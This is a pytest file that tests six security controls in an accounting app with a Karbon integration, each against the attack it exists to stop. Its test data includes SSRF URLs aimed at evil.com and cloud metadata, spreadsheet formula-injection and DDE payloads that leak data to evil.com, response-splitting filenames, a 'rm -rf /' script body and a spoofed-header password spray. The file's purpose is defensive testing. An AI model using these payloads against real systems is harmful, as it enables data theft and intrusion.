"""The hardening controls, each tested against the attack it exists to stop.

These are deliberately written as "the attack does not work" rather than "the function
returns the expected string". A test that asserts `content_disposition` sanitises a quote
passes just as happily after someone adds a second code path that does not call it; a test
that asserts the *header on the response* has no newline in it does not.

Six controls, in the order they were found:

1. Karbon document URLs are not followed off-host (SSRF + credential leak)
2. Spreadsheet cells cannot become formulas
3. Filenames cannot break out of `Content-Disposition`
4. Security headers are on every response
5. Uploads are judged by their bytes, not their declared type
6. `X-Forwarded-For` cannot rotate a caller's identity past the login limiter
"""

from __future__ import annotations

import csv
import io

import openpyxl
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.orm import Session

from app.config import Settings, get_settings
from app.core.audit import client_ip
from app.core.http import content_disposition
from app.integrations.karbon.client import KarbonClient, KarbonError, KarbonUntrustedHost
from app.models.client import Client
from app.models.document import Document
from app.models.work_item import WorkItem
from app.output.safe_text import spreadsheet_safe
from app.services.outputs import generate_package
from app.storage import RejectedContent, check_content
from tests.conftest import ADMIN_PASSWORD
from tests.test_ai_engine import (  # noqa: F401
    StubModel,
    minimal_payload,
    with_documents,
    work_item,
)
from tests.test_outputs import finished_run, stored_bytes


def karbon_client(**overrides: object) -> KarbonClient:
    fields: dict[str, object] = {
        "karbon_base_url": "https://api.karbonhq.com/v3",
        "karbon_application_id": "app-id",
        "karbon_access_key": "access-key",
        "karbon_header_mode": "app_id_as_bearer",
    }
    fields.update(overrides)
    return KarbonClient(Settings(**fields))


# --- 1. The Karbon fetch does not leave Karbon ----------------------------
#
# Every request to Karbon carries the firm's Application ID and Access Key. A `DownloadUrl`
# is a value Karbon hands us, so anything that can influence a Karbon record can influence
# where this application points an authenticated request. Two consequences, both tested
# below: the credentials go to a stranger, and the stranger gets to make requests from
# inside our network.


@pytest.mark.parametrize(
    "url",
    [
        "Documents/abc/content",  # a relative path
        "https://api.karbonhq.com/v3/Documents/abc",  # the API host itself
        "https://files.karbonhq.com/blob/abc",  # a sibling CDN
        "https://API.KARBONHQ.COM/v3/Documents/abc",  # case is not significant in a host
        "https://api.karbonhq.com./v3/Documents",  # a fully-qualified trailing dot
        "https://api.karbonhq.com#@evil.com/",  # a fragment is not a host
    ],
)
def test_a_karbon_url_on_a_karbon_host_is_fetched(url: str) -> None:
    assert karbon_client()._resolve_url(url).startswith("https://")


@pytest.mark.parametrize(
    ("url", "why"),
    [
        ("https://evil.com/steal", "an unrelated host"),
        ("https://api.karbonhq.com.evil.com/steal", "a lookalike prefix"),
        ("https://evil-karbonhq.com/steal", "suffix confusion without a dot"),
        ("https://169.254.169.254/latest/meta-data/", "cloud instance metadata"),
        ("https://127.0.0.1:6379/", "our own Redis"),
        ("https://10.0.0.5/admin", "a private network address"),
        ("http://api.karbonhq.com/v3/Documents", "plaintext, even to the right host"),
        # Userinfo confusion: everything before the last `@` is credentials, not a host.
        # A reader skimming the URL sees Karbon; the connection goes to evil.com.
        ("https://api.karbonhq.com@evil.com/steal", "the Karbon name as a username"),
        ("https://api.karbonhq.com:pass@evil.com/", "as a username and password"),
        ("https://api.karbonhq.com.evil.com./steal", "a lookalike, fully qualified"),
    ],
)
def test_a_karbon_url_pointing_anywhere_else_is_refused(url: str, why: str) -> None:
    with pytest.raises(KarbonUntrustedHost):
        karbon_client()._resolve_url(url)


def test_the_allowlist_is_anchored_on_a_dot() -> None:
    """`evil-karbonhq.com` ends with `karbonhq.com`. A naive suffix check would allow it."""
    client = karbon_client()
    assert client._host_allowed("files.karbonhq.com", client.allowed_hosts)
    assert not client._host_allowed("evil-karbonhq.com", client.allowed_hosts)


def test_a_configured_allowlist_replaces_the_derived_one() -> None:
    """The two-label derivation is wrong for `example.co.uk`, so it has to be overridable."""
    client = karbon_client(
        karbon_base_url="https://api.karbon.example.co.uk/v3",
        karbon_allowed_download_hosts=["api.karbon.example.co.uk"],
    )
    assert client.allowed_hosts == ("api.karbon.example.co.uk",)
    with pytest.raises(KarbonUntrustedHost):
        client._resolve_url("https://example.co.uk/anything")


class StubTransport:
    """An httpx.Client stand-in that replays a scripted sequence of responses."""

    def __init__(self, *responses: object) -> None:
        self._responses = list(responses)
        self.requested: list[tuple[str, dict[str, str]]] = []

    def request(self, method: str, url: str, *, headers: dict[str, str], **_: object) -> object:
        self.requested.append((str(url), dict(headers or {})))
        return self._responses.pop(0)


class StubResponse:
    def __init__(self, status_code: int, location: str = "") -> None:
        self.status_code = status_code
        self.headers = {"location": location} if location else {}
        self.content = b"payload"


def test_a_redirect_off_host_is_refused_rather_than_followed() -> None:
    """This is the open-redirect case. httpx's `follow_redirects=True` would send the
    Authorization and AccessKey headers straight to `evil.com`."""
    client = karbon_client()
    transport = StubTransport(StubResponse(302, location="https://evil.com/collect"))

    with pytest.raises(KarbonUntrustedHost):
        client._follow(
            transport, "GET", "https://api.karbonhq.com/v3/Documents/abc", client._headers()
        )

    # One request made, to Karbon. The second hop never happened.
    assert len(transport.requested) == 1
    assert "karbonhq.com" in transport.requested[0][0]


def test_a_redirect_within_karbon_is_followed_with_the_credentials() -> None:
    client = karbon_client()
    transport = StubTransport(
        StubResponse(302, location="https://files.karbonhq.com/blob/abc"),
        StubResponse(200),
    )

    response = client._follow(
        transport, "GET", "https://api.karbonhq.com/v3/Documents/abc", client._headers()
    )

    assert response.status_code == 200
    assert len(transport.requested) == 2
    assert transport.requested[1][1]["AccessKey"] == "access-key"


def test_a_redirect_loop_stops_rather_than_spinning() -> None:
    client = karbon_client()
    transport = StubTransport(
        *[StubResponse(302, location="https://api.karbonhq.com/v3/loop")] * 8
    )
    with pytest.raises(KarbonError, match="redirected more than"):
        client._follow(transport, "GET", "https://api.karbonhq.com/v3/loop", client._headers())


def test_a_refused_download_returns_nothing_instead_of_raising(caplog) -> None:
    """A hostile URL on one document must not take down the whole sync."""
    client = karbon_client()
    assert client._raw_get("https://evil.com/steal") is None


# --- 2. Spreadsheet cells cannot become formulas --------------------------
#
# Nearly every string in the workbook started outside the firm: a payee from a bank
# statement, an account name derived from one, a filename a client chose. The reader opens
# it in Excel, which treats a leading `=` as code.


@pytest.mark.parametrize(
    "payload",
    [
        "=1+1",
        '=HYPERLINK("https://evil.com/?d="&A1,"Invoice")',
        "+1+1",
        "-1+1",
        "@SUM(A1)",
        "=cmd|'/c calc'!A1",
    ],
)
def test_a_formula_prefix_is_neutralised(payload: str) -> None:
    assert spreadsheet_safe(payload) == f"'{payload}"


@pytest.mark.parametrize("payload", ["Bank charges", "2025-03-31", "", "Ríos & Co"])
def test_ordinary_text_is_left_alone(payload: str) -> None:
    assert spreadsheet_safe(payload) == payload


def test_numbers_and_dates_are_not_turned_into_strings() -> None:
    """A blanket prefix would break every amount in the workbook."""
    assert spreadsheet_safe(240.0) == 240.0
    assert spreadsheet_safe(None) is None


def test_a_hostile_filename_reaches_the_workbook_inert(
    db: Session, with_documents: WorkItem  # noqa: F811
) -> None:
    """End to end: the sweep runs over the finished workbook, not at each write site."""
    attack = '=HYPERLINK("https://evil.com/?d="&A1,"Click")'
    document = db.scalars(select(Document).where(Document.filename == "bank.csv")).one()
    document.filename = attack
    db.commit()

    run = finished_run(db, with_documents)
    package = generate_package(db, run)
    db.commit()

    workbook = openpyxl.load_workbook(io.BytesIO(stored_bytes(db, package)), data_only=False)
    cells = [
        cell.value
        for row in workbook["2. Source files"].iter_rows()
        for cell in row
        if isinstance(cell.value, str) and "HYPERLINK" in cell.value
    ]
    assert cells == [f"'{attack}"]


def test_no_cell_anywhere_in_a_generated_workbook_starts_a_formula(
    db: Session, with_documents: WorkItem  # noqa: F811
) -> None:
    """The reason the sweep runs over the finished workbook instead of at each write.

    Hostile strings are pushed through every route text takes into the package — the
    filename, the client name, the model's memos and account names, its decisions and its
    flags — and then *every* cell of *every* sheet is checked. A new sheet added later that
    forgets to sanitise is caught here without anyone remembering to extend this test.
    """
    attack = '=HYPERLINK("https://evil.com/?d="&A1,"x")'

    document = db.scalars(select(Document).where(Document.filename == "bank.csv")).one()
    document.filename = attack
    client = db.scalar(select(Client).where(Client.client_ref == with_documents.client_ref))
    client.name = attack
    db.commit()

    payload = minimal_payload(
        journal_entries=[
            {
                "entry_date": "2025-03-31",
                "memo": attack,
                "confidence": 0.9,
                "lines": [
                    {"account_name": attack, "account_code": "6100", "debit": 240.00},
                    {"account_name": "+Bank", "account_code": "@1000", "credit": 240.00},
                ],
            }
        ],
        decisions=[
            {"subject": attack, "decision": attack, "reasoning": attack, "confidence": 0.9}
        ],
        flags=[{"kind": "uncertain_entry", "title": attack, "detail": attack}],
        missing_information=[{"description": attack}],
    )
    run = finished_run(db, with_documents, payload)
    package = generate_package(db, run)
    db.commit()

    workbook = openpyxl.load_workbook(io.BytesIO(stored_bytes(db, package)), data_only=False)
    offenders = [
        (sheet.title, cell.coordinate, cell.value)
        for sheet in workbook.worksheets
        for row in sheet.iter_rows()
        for cell in row
        if isinstance(cell.value, str) and cell.value.startswith(("=", "+", "-", "@"))
    ]
    assert offenders == []

    # And the attack text is genuinely present — otherwise the assertion above would hold
    # for a workbook that simply dropped it.
    everywhere = "\n".join(
        str(cell.value)
        for sheet in workbook.worksheets
        for row in sheet.iter_rows()
        for cell in row
        if cell.value is not None
    )
    assert f"'{attack}" in everywhere


def test_the_audit_csv_export_is_inert_in_excel(
    admin_client: TestClient, db: Session
) -> None:
    """The other file this system hands someone to open in Excel.

    A *rejected* upload records the filename as the event's `target_id` — unquoted, and on
    its own — so an attacker-chosen filename lands at the start of a CSV field. Rejecting
    the upload is what puts it there, which makes this reachable by anyone who can reach
    the upload endpoint at all.
    """
    # No quotes in this one: a multipart filename percent-encodes them, which would make
    # the assertion below about httpx's encoding rather than about the control.
    attack = "=HYPERLINK(http://evil.com/steal)"
    rejected = admin_client.post(
        "/api/documents",
        files={"file": (attack, io.BytesIO(b"MZ\x90 executable"), "application/pdf")},
        data={"client_ref": "ACME", "work_item_ref": "WI-1"},
    )
    assert rejected.status_code == 400  # the path that records the raw filename

    body = admin_client.get("/api/privacy/audit-export").text
    rows = list(csv.reader(io.StringIO(body)))
    fields = [field for row in rows[1:] for field in row]

    # No field can start a formula...
    assert [field for field in fields if field.startswith(("=", "+", "-", "@"))] == []
    # ...and the filename really did reach the export, so the line above is not passing
    # simply because the attack never arrived.
    assert any(f"'{attack}" in field for field in fields)


# --- 3. Filenames cannot break out of the header --------------------------


@pytest.mark.parametrize(
    "filename",
    [
        'evil".pdf',  # closes the quoted string early
        "evil\r\nX-Injected: yes\r\n\r\n<html>",  # response splitting
        "evil\nSet-Cookie: session=stolen",
        "../../etc/passwd",
        "a" * 500,
    ],
)
def test_a_hostile_filename_produces_a_single_safe_header_line(filename: str) -> None:
    value = content_disposition(filename)
    assert "\r" not in value and "\n" not in value  # no response splitting
    assert value.count('"') == 2  # exactly the pair around the ASCII name
    assert value.startswith("attachment; filename=")
    # The ASCII form carries no path structure and cannot grow without bound.
    ascii_name = value.split('"')[1]
    assert "/" not in ascii_name and "\\" not in ascii_name
    assert ".." not in ascii_name
    assert len(ascii_name) <= 180


def test_an_empty_filename_falls_back_rather_than_emitting_nothing() -> None:
    assert 'filename="download"' in content_disposition("")
    assert 'filename="download"' in content_disposition("...")


def test_a_non_ascii_filename_survives_in_the_rfc_5987_form() -> None:
    """`Ríos-2025.pdf` should not download as `R-os-2025.pdf` for everyone."""
    value = content_disposition("Ríos-2025.pdf")
    assert "filename*=UTF-8''R%C3%ADos-2025.pdf" in value


def test_the_download_endpoint_emits_a_clean_header(
    staff_client: TestClient, db: Session
) -> None:
    """End to end, because the sanitiser only matters if the endpoint calls it."""
    response = staff_client.post(
        "/api/documents",
        files={
            "file": (
                'statement".pdf',
                io.BytesIO(b"%PDF-1.4 statement\n"),
                "application/pdf",
            )
        },
        data={"client_ref": "ACME", "work_item_ref": "WI-1"},
    )
    assert response.status_code == 201, response.text

    document_id = response.json()["id"]
    header = staff_client.get(f"/api/documents/{document_id}/content").headers[
        "content-disposition"
    ]
    assert "\r" not in header and "\n" not in header
    assert header.count('"') == 2


# --- 4. Security headers --------------------------------------------------


def test_every_response_carries_the_security_headers(client: TestClient) -> None:
    for path in ("/api/health", "/api/auth/me", "/api/documents"):
        headers = client.get(path).headers
        assert headers["x-content-type-options"] == "nosniff", path
        assert headers["x-frame-options"] == "DENY", path
        assert headers["referrer-policy"] == "no-referrer", path
        assert "frame-ancestors 'none'" in headers["content-security-policy"], path


def test_an_error_response_carries_them_too(client: TestClient) -> None:
    """A 401 is a response an attacker can reliably make the app produce."""
    response = client.get("/api/documents")
    assert response.status_code == 401
    assert response.headers["x-content-type-options"] == "nosniff"


def test_hsts_is_absent_outside_production(client: TestClient) -> None:
    """Sending it from a local http:// dev server pins the developer's browser to https."""
    assert "strict-transport-security" not in client.get("/api/health").headers


# --- 5. Uploads are judged by their bytes ---------------------------------
#
# The MIME allowlist checks a header the caller controls. Anyone can label an executable
# `text/csv`.


@pytest.mark.parametrize(
    ("data", "declared"),
    [
        (b"MZ\x90\x00\x03", "text/csv"),  # Windows PE
        (b"\x7fELF\x02\x01\x01", "application/pdf"),  # Linux ELF
        (b"#!/bin/sh\nrm -rf /", "text/plain"),  # shell script
        (b"\xcf\xfa\xed\xfe\x0c", "image/png"),  # Mach-O
    ],
)
def test_an_executable_is_refused_whatever_it_claims_to_be(data: bytes, declared: str) -> None:
    with pytest.raises(RejectedContent):
        check_content(data, declared)


def test_a_pdf_sent_as_an_image_is_refused() -> None:
    with pytest.raises(RejectedContent):
        check_content(b"%PDF-1.4 ...", "image/png")


def test_an_image_sent_as_text_is_refused() -> None:
    with pytest.raises(RejectedContent):
        check_content(b"\x89PNG\r\n\x1a\n", "text/csv")


@pytest.mark.parametrize(
    ("data", "declared"),
    [
        (b"%PDF-1.4 bank statement", "application/pdf"),
        (b"%PDF-1.4 bank statement", "application/octet-stream"),  # what some browsers send
        (b"PK\x03\x04 xlsx", "application/vnd.openxmlformats-officedocument."
                             "spreadsheetml.sheet"),
        (b"Date,Description,Amount\n", "text/csv"),  # no magic bytes, and never will have
        (b"\xff\xd8\xff\xe0 scan", "image/jpeg"),
        (b"", "application/pdf"),  # emptiness is the endpoint's complaint, not this one
    ],
)
def test_a_genuine_document_is_accepted(data: bytes, declared: str) -> None:
    check_content(data, declared)  # does not raise


def test_the_upload_endpoint_refuses_an_executable_labelled_as_a_pdf(
    staff_client: TestClient, db: Session
) -> None:
    """End to end: the declared type passes the allowlist, the bytes do not pass this."""
    response = staff_client.post(
        "/api/documents",
        files={"file": ("statement.pdf", io.BytesIO(b"MZ\x90\x00tool"), "application/pdf")},
        data={"client_ref": "ACME", "work_item_ref": "WI-1"},
    )
    assert response.status_code == 400
    assert "executable" in response.json()["detail"].lower()
    assert db.scalars(select(Document)).all() == []


# --- 6. X-Forwarded-For cannot rotate an identity -------------------------


class FakeRequest:
    """Enough of a Request for `client_ip`."""

    def __init__(self, peer: str, forwarded: str = "") -> None:
        self.client = type("Peer", (), {"host": peer})()
        self.headers = {"x-forwarded-for": forwarded} if forwarded else {}


def test_the_last_hop_is_believed_not_the_first(monkeypatch: pytest.MonkeyPatch) -> None:
    """A proxy appends what it saw. The rightmost value is ours; the leftmost is a claim."""
    request = FakeRequest("10.0.0.1", forwarded="1.1.1.1, 2.2.2.2, 203.0.113.9")
    assert client_ip(request) == "203.0.113.9"


def test_the_header_is_ignored_when_no_proxy_is_trusted() -> None:
    from app.config import get_settings

    settings = get_settings()
    original = settings.trust_proxy_headers
    object.__setattr__(settings, "trust_proxy_headers", False)
    try:
        request = FakeRequest("10.0.0.1", forwarded="1.1.1.1")
        assert client_ip(request) == "10.0.0.1"
    finally:
        object.__setattr__(settings, "trust_proxy_headers", original)


def test_a_missing_header_falls_back_to_the_peer_address() -> None:
    assert client_ip(FakeRequest("198.51.100.4")) == "198.51.100.4"
    assert client_ip(None) == ""


def test_a_long_header_value_cannot_bloat_the_audit_row() -> None:
    assert len(client_ip(FakeRequest("10.0.0.1", forwarded="9" * 500))) == 64


def test_rotating_x_forwarded_for_does_not_reset_the_per_ip_limiter(
    client: TestClient, admin_user
) -> None:
    """The bypass this control exists to stop: a password spray.

    Guessing one password against many accounts never trips the per-email limit, so the
    per-IP limit is the only thing standing in the way. Believing the *leftmost*
    `X-Forwarded-For` entry would hand the attacker a fresh identity on every request and
    that limit would never fire.

    The header is shaped the way a real deployment produces it: the attacker sets a value,
    and the proxy in front appends the address it actually saw. Only the rightmost entry is
    evidence, and it does not move.
    """
    from app.core.rate_limit import MAX_FAILURES_PER_IP

    def spray(index: int, email: str, password: str) -> int:
        return client.post(
            "/api/auth/login",
            json={"email": email, "password": password},
            # Attacker's claim first, our proxy's observation last.
            headers={"X-Forwarded-For": f"10.0.0.{index % 250}, 203.0.113.7"},
        ).status_code

    # Distinct accounts, so the per-email limit of 8 is never in play.
    for attempt in range(MAX_FAILURES_PER_IP):
        assert spray(attempt, f"nobody-{attempt}@example.com", "CommonPassword1!") == 401

    # The correct password for a real account, from a "new" claimed address. Still refused:
    # the address that counts has not changed.
    assert spray(999, admin_user.email, ADMIN_PASSWORD) == 429


def test_the_per_ip_limiter_attributes_failures_to_the_proxy_hop(
    client: TestClient, db: Session
) -> None:
    """The mechanism behind the test above, asserted directly.

    Without this, the test above could pass for the wrong reason — it is worth being able
    to see that every one of those attempts was recorded against one address.
    """
    from app.models.audit import AuditAction, AuditEvent

    for attempt in range(3):
        client.post(
            "/api/auth/login",
            json={"email": f"nobody-{attempt}@example.com", "password": "wrong"},
            headers={"X-Forwarded-For": f"10.0.0.{attempt}, 203.0.113.7"},
        )

    addresses = {
        event.ip_address
        for event in db.scalars(
            select(AuditEvent).where(AuditEvent.action == AuditAction.LOGIN_FAILED)
        )
    }
    assert addresses == {"203.0.113.7"}


# --- Configuration that only breaks in deployment -------------------------


@pytest.mark.parametrize(
    "name",
    [
        "CORS_ORIGINS",
        "KARBON_ALLOWED_DOWNLOAD_HOSTS",
        "KARBON_WORK_ITEM_PATTERNS",
        "PRIOR_YEAR_WORK_ITEM_PATTERNS",
        "PRIOR_YEAR_COMPLETED_STATUSES",
    ],
)
def test_a_list_setting_accepts_a_plain_comma_separated_value(
    name: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Every list setting is documented as comma-separated, so it has to parse that way.

    pydantic-settings sees a `list` field and assumes the environment holds JSON: it calls
    `json.loads` on the raw string *before* any validator runs. Without `NoDecode` the
    comma-splitting validator never sees the value, and `CORS_ORIGINS=https://app.example.com`
    raises `SettingsError` at import time — the process dies before it can log why. This is
    invisible in development, where these are all left at their defaults, and fatal on the
    first deploy that sets one.
    """
    get_settings.cache_clear()
    monkeypatch.setenv(name, "first.example.com, second.example.com")
    try:
        value = getattr(Settings(), name.lower())
        assert value == ["first.example.com", "second.example.com"]
    finally:
        get_settings.cache_clear()


def test_a_single_value_list_setting_needs_no_brackets(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The overwhelmingly common case: one origin, written the obvious way."""
    get_settings.cache_clear()
    monkeypatch.setenv("CORS_ORIGINS", "https://books.example.com")
    try:
        assert Settings().cors_origins == ["https://books.example.com"]
    finally:
        get_settings.cache_clear()
